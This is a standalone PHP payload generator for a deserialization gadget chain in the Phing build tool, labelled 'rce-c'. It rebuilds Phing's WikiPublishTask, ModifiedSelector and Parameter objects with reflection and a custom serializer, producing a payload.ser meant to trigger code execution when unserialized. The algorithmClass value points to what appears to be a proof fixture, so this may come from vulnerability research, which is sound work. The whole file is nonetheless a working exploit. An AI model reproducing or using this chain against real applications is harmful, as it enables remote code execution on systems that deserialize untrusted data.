<?php
/**
 * PHP deserialization-chain payload generator
 * project: phing  chain: rce-c
 * chain: same → outer `ModifiedSelector::configure` → `strpos(Parameter::getName())` casts *inner* selector (`Parameter` value) → inner `configure → Phing.php:1021` ← inner `ModifiedSelector.php:181
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-c.php > payload.ser
 */

namespace Phing\Task\Ext {
#[\AllowDynamicProperties]
class WikiPublishTask {
    public $project;
    public $location;
    public $description;
    public $target;
    public $taskType;
    public $taskName;
    public $wrapper;
    public $invalid;
    public $replacement;
    public $apiUrl;
    public $apiUser;
    public $apiPassword;
    public $id;
    public $title;
    public $content;
    public $mode;
    public $modeMap;
    public $curl;
    public $apiEditToken;
    public $cookiesFile;
}
}

namespace Phing\Type\Selector {
#[\AllowDynamicProperties]
class ModifiedSelector {
    public $project;
    public $location;
    public $description;
    public $checked;
    public $ref;
    public $errmsg;
    public $cause;
    public $parameters;
    public $cacheName;
    public $cacheClass;
    public $algoName;
    public $algorithmClass;
    public $compName;
    public $comparatorClass;
    public $update;
    public $selectDirectories;
    public $cache;
    public $algorithm;
    public $comparator;
    public $delayUpdate;
    public $modified;
    public $isConfigured;
    public $cachefile;
    public $configParameter;
    public $specialParameter;
}
}

namespace Phing\Type {
#[\AllowDynamicProperties]
class Parameter {
    public $project;
    public $location;
    public $description;
    public $checked;
    public $ref;
    public $name;
    public $type;
    public $value;
    public $parameters;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Phing\\Task\\Ext\\WikiPublishTask'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00target", "\x00*\x00taskType", "\x00*\x00taskName", "\x00*\x00wrapper", "\x00Phing\\Task\x00invalid", "\x00Phing\\Task\x00replacement", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiUrl", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiUser", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiPassword", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00id", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00title", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00content", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00mode", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00modeMap", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00curl", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiEditToken", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00cookiesFile"];
setp($v1, "project", null);
setp($v1, "location", null);
setp($v1, "description", null);
setp($v1, "target", null);
setp($v1, "taskType", null);
setp($v1, "taskName", null);
setp($v1, "wrapper", null);
setp($v1, "invalid", null);
setp($v1, "replacement", null);
setp($v1, "apiUrl", null);
setp($v1, "apiUser", null);
setp($v1, "apiPassword", null);
setp($v1, "id", null);
setp($v1, "title", null);
setp($v1, "content", null);
setp($v1, "mode", "append");
setp($v1, "modeMap", ["overwrite" => "text", "append" => "appendtext", "prepend" => "prependtext"]);
setp($v1, "curl", null);
setp($v1, "apiEditToken", null);
$v24 = (new \ReflectionClass('Phing\\Type\\Selector\\ModifiedSelector'))->newInstanceWithoutConstructor();
$v24->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00checked", "\x00Phing\\Type\\DataType\x00ref", "\x00Phing\\Type\\Selector\\BaseSelector\x00errmsg", "\x00Phing\\Type\\Selector\\BaseSelector\x00cause", "\x00*\x00parameters", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cacheName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cacheClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algoName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algorithmClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00compName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00comparatorClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00update", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00selectDirectories", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cache", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algorithm", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00comparator", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00delayUpdate", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00modified", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00isConfigured", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cachefile", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00configParameter", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00specialParameter"];
setp($v24, "project", null);
setp($v24, "location", null);
setp($v24, "description", null);
setp($v24, "checked", true);
setp($v24, "ref", null);
setp($v24, "errmsg", null);
setp($v24, "cause", null);
setp($v24, "parameters", null);
setp($v24, "cacheName", null);
setp($v24, "cacheClass", null);
setp($v24, "algoName", null);
setp($v24, "algorithmClass", null);
setp($v24, "compName", null);
setp($v24, "comparatorClass", null);
setp($v24, "update", true);
setp($v24, "selectDirectories", true);
setp($v24, "cache", null);
setp($v24, "algorithm", null);
setp($v24, "comparator", null);
setp($v24, "delayUpdate", true);
setp($v24, "modified", 0);
setp($v24, "isConfigured", false);
setp($v24, "cachefile", null);
$v49 = (new \ReflectionClass('Phing\\Type\\Parameter'))->newInstanceWithoutConstructor();
$v49->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00checked", "\x00Phing\\Type\\DataType\x00ref", "\x00*\x00name", "\x00*\x00type", "\x00*\x00value", "\x00*\x00parameters"];
setp($v49, "project", null);
setp($v49, "location", null);
setp($v49, "description", null);
setp($v49, "checked", true);
setp($v49, "ref", null);
$v55 = (new \ReflectionClass('Phing\\Type\\Selector\\ModifiedSelector'))->newInstanceWithoutConstructor();
$v55->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00checked", "\x00Phing\\Type\\DataType\x00ref", "\x00Phing\\Type\\Selector\\BaseSelector\x00errmsg", "\x00Phing\\Type\\Selector\\BaseSelector\x00cause", "\x00*\x00parameters", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cacheName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cacheClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algoName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algorithmClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00compName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00comparatorClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00update", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00selectDirectories", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cache", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algorithm", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00comparator", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00delayUpdate", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00modified", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00isConfigured", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cachefile", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00configParameter", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00specialParameter"];
setp($v55, "project", null);
setp($v55, "location", null);
setp($v55, "description", null);
setp($v55, "checked", true);
setp($v55, "ref", null);
setp($v55, "errmsg", null);
setp($v55, "cause", null);
setp($v55, "parameters", null);
setp($v55, "cacheName", null);
setp($v55, "cacheClass", null);
setp($v55, "algoName", null);
setp($v55, "algorithmClass", "expand\\proof\\rcecfixture");
setp($v55, "compName", null);
setp($v55, "comparatorClass", null);
setp($v55, "update", true);
setp($v55, "selectDirectories", true);
setp($v55, "cache", null);
setp($v55, "algorithm", null);
setp($v55, "comparator", null);
setp($v55, "delayUpdate", true);
setp($v55, "modified", 0);
setp($v55, "isConfigured", false);
setp($v55, "cachefile", null);
setp($v55, "configParameter", []);
setp($v55, "specialParameter", []);
setp($v49, "name", $v55);
setp($v49, "type", null);
setp($v49, "value", "x");
setp($v49, "parameters", []);
setp($v24, "configParameter", [0 => $v49]);
setp($v24, "specialParameter", []);
setp($v1, "cookiesFile", $v24);

echo hunt_ws($v1);
}
